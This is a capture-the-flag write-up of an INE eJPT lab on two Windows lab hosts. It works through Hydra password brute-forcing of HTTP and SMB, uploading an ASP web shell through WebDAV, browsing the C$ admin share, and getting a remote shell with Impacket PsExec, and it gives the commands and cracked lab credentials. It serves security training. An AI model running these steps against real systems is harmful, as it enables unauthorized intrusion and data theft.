# INE eJPT – Host & Network Penetration Testing

## System/Host-Based Attacks – CTF 1

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Host & Network Penetration Testing  
**Module:** System/Host-Based Attacks  
**Lab:** CTF 1  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Flag 1 – HTTP Authentication and WebDAV Enumeration
3. Flag 2 – IIS WebDAV Exploitation and Command Execution
4. Flag 3 – SMB Authentication and Share Enumeration
5. Flag 4 – Windows Remote Access Using Impacket PsExec
6. Tools Used
7. Key Takeaways

---

## 1. Overview

The objective of this lab was to perform host-based penetration testing against two Windows target machines and identify weaknesses in authentication mechanisms, exposed file-sharing services, and remote access configurations.

During this assessment, I performed password auditing against an HTTP authentication service, investigated an exposed WebDAV directory on Microsoft IIS, obtained command execution through an uploaded ASP web shell, enumerated SMB shares, and used Impacket to gain remote access to a Windows machine.

The assessment consisted of four challenges distributed across two target machines.

**Targets:**

- `target1.ine.local`
- `target2.ine.local`

---

## 2. Flag 1 – HTTP Authentication and WebDAV Enumeration

**Hint:**

"User 'bob' might not have chosen a strong password. Try common passwords."

**Target:** `target1.ine.local`

### Methodology

This hint suggested that the target might be using weak authentication credentials, making it a suitable candidate for a password-auditing attack.

I started by performing an initial service and version detection scan using Nmap.

```bash
nmap -sV -F -T4 target1.ine.local
```

The scan revealed the following open ports:

- 80 – HTTP
- 135 – MSRPC
- 139 – NetBIOS
- 445 – SMB
- 3389 – RDP

I accessed the web application through the browser:

```text
http://target1.ine.local
```

The web server requested authentication credentials.

Based on the hint, I decided to perform a password audit against the HTTP authentication service using Hydra.

```bash
hydra -l bob -P /usr/share/wordlists/metasploit/unix_passwords.txt target1.ine.local http-get /
```

The attack successfully identified valid credentials:

```text
Username: bob
Password: password_123321
```

I used the discovered credentials to authenticate to the web application.

After logging in, I identified the web server as Microsoft IIS (Internet Information Services).

### Directory Enumeration

To identify potentially exposed directories, I performed directory enumeration using Gobuster.

```bash
gobuster dir -u http://target1.ine.local -w /usr/share/wordlists/dirb/common.txt
```

The enumeration revealed an interesting directory:

```text
/webdav
```

I accessed the discovered directory through the browser:

```text
http://target1.ine.local/webdav
```

The directory listing revealed several files, including:

```text
flag1.txt
```

I accessed the file and retrieved the first flag.

<img width="1254" height="650" alt="flag1" src="https://github.com/user-attachments/assets/9d3a7da5-5a14-4b98-963f-51aed10b7009" />
**FLAG 1 – CAPTURED**

---

## 3. Flag 2 – IIS WebDAV Exploitation and Command Execution

**Hint:**

"Valuable files are often on the C: drive. Explore it thoroughly."

**Target:** `target1.ine.local`

### Methodology

This hint suggested that the second flag was stored somewhere on the Windows C: drive.

Since I had already discovered an accessible WebDAV directory, I decided to investigate whether the server allowed uploading executable ASP files.

Instead of relying on a reverse shell, I chose to use an ASP web shell to interact with the target directly through the browser.

### Accessing WebDAV

I used Cadaver to interact with the WebDAV service through a command-line interface.

```bash
cadaver http://target1.ine.local/webdav
```

I authenticated using the previously discovered credentials:

```text
Username: bob
Password: password_123321
```

After successful authentication, I uploaded the ASP web shell:

```text
put /usr/share/webshells/asp/webshell.asp
```

### Command Execution

I returned to the browser and refreshed the WebDAV directory.

The uploaded file appeared:

```text
webshell.asp
```

I accessed the uploaded ASP file through the browser.

The page displayed an input field that allowed me to execute operating system commands on the target.

To verify command execution, I ran:

```cmd
whoami
```

The server successfully returned the current Windows security context.

This confirmed that the uploaded ASP file was being executed by IIS.

### Retrieving the Flag

Since the hint specifically mentioned the C: drive, I used the web shell to inspect the flag file.

```cmd
type C:\flag2.txt
```

The command returned the contents of the file, revealing the second flag.
<img width="1267" height="659" alt="flag2" src="https://github.com/user-attachments/assets/3ad39359-9c99-4a07-9737-929262cc3a4c" />

**FLAG 2 – CAPTURED**

---

## 4. Flag 3 – SMB Authentication and Share Enumeration

**Hint:**

"SMB share might contain hidden files. Check the available shares."

**Target:** `target2.ine.local`

### Methodology

This task required investigating SMB shares on the second target machine.

I started by enumerating the available SMB shares without providing credentials.

```bash
smbclient -L //target2.ine.local
```

The server denied access, indicating that authentication was required.

Based on the challenge context, I decided to perform a password audit against the SMB service using Hydra.

### Credential Discovery

I used the Metasploit username and password wordlists:

```bash
hydra -L /usr/share/wordlists/metasploit/unix_users.txt -P /usr/share/wordlists/metasploit/unix_passwords.txt smb://target2.ine.local
```

The password audit successfully identified valid credentials:

```text
Username: administrator
Password: pineapple
```

### SMB Share Enumeration

Using the discovered credentials, I enumerated the available SMB shares again:

```bash
smbclient -L //target2.ine.local -U administrator
```

I entered the discovered password when prompted:

```text
pineapple
```

The enumeration revealed accessible shares, including the administrative share:

```text
C$
```

Since `C$` provides access to the Windows C: drive for authorized administrative accounts, I connected to it using the discovered credentials.

```bash
smbclient //target2.ine.local/C$ -U administrator
```

After authentication, I listed the available files:

```text
ls
```

I located the flag file:

```text
flag3.txt
```

I downloaded it:

```text
get flag3.txt
```

After exiting the SMB client, I inspected the downloaded file:

```bash
cat flag3.txt
```

The file revealed the third flag.

<img width="1228" height="657" alt="flag3" src="https://github.com/user-attachments/assets/2b455e84-d894-41af-8867-3eb6cdc52540" />

**FLAG 3 – CAPTURED**

---

## 5. Flag 4 – Windows Remote Access Using Impacket PsExec

**Hint:**

"The desktop directory might have what you're looking for. Enumerate its contents."

**Target:** `target2.ine.local`

### Methodology

The final task required accessing the Windows Desktop directory on the second target machine.

Since I had already discovered valid administrative credentials and confirmed access to the SMB administrative share, I decided to use Impacket PsExec to obtain an interactive shell on the target.

### Obtaining Remote Access

Impacket is a collection of Python classes and tools used to interact with network protocols, including SMB.

Its PsExec implementation allows an authenticated user with sufficient privileges to execute commands remotely through SMB.

I executed:

```bash
impacket-psexec administrator:pineapple@target2.ine.local
```

The authentication was successful, and I obtained an interactive command shell on the Windows target.

### Post-Exploitation

I navigated to the root of the C: drive:

```cmd
cd C:\
```

Next, I navigated to the Administrator Desktop directory:

```cmd
cd \Users\Administrator\Desktop
```

I listed the directory contents:

```cmd
dir
```

I located the final flag and inspected its contents:

```cmd
type flag4.txt
```

The command revealed the fourth flag, completing the assessment.

<img width="1258" height="670" alt="flag4" src="https://github.com/user-attachments/assets/1559b4ae-0d00-4e09-bf5a-c10b0e5a20a5" />

**FLAG 4 – CAPTURED**

---

## 6. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service/version detection |
| Hydra | HTTP and SMB password auditing |
| Gobuster | Web directory enumeration |
| Cadaver | Command-line interaction with WebDAV |
| ASP Web Shell | Executing Windows commands through IIS |
| SMBClient | Enumerating and accessing SMB shares |
| Impacket PsExec | Obtaining an interactive remote Windows shell |
| Linux CLI | Wordlist inspection and local file management |
| Windows CMD | Windows directory enumeration and flag retrieval |

---

## 7. Key Takeaways

This lab demonstrated several important host-based penetration testing techniques against Windows systems.

- **Password Auditing:** Identifying weak credentials through password auditing against HTTP and SMB authentication services.
- **IIS Enumeration:** Identifying Microsoft IIS and discovering exposed WebDAV directories.
- **WebDAV Exploitation:** Investigating file upload permissions and abusing insecure configurations to upload executable ASP files.
- **Windows Command Execution:** Using an ASP web shell to execute operating system commands and inspect sensitive files.
- **SMB Enumeration:** Identifying accessible network shares and investigating administrative shares such as C$.
- **Credential Reuse:** Using discovered credentials to access additional services and resources.
- **Impacket PsExec:** Leveraging administrative SMB access to obtain an interactive Windows shell.
- **Windows Post-Exploitation:** Navigating Windows directories and retrieving sensitive information from the target system.

These techniques demonstrate how weak authentication, exposed file-sharing services, and insecure web server configurations can provide multiple paths to access sensitive information on Windows systems.

---

## Assessment Results

| Metric | Result |
|---|---|
| Total Flags | 4 |
| Captured Flags | 4 |
| Completion Status | Completed |
| Assessment Category | System/Host-Based Attacks |
| Target Machines | 2 |

**4 / 4 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
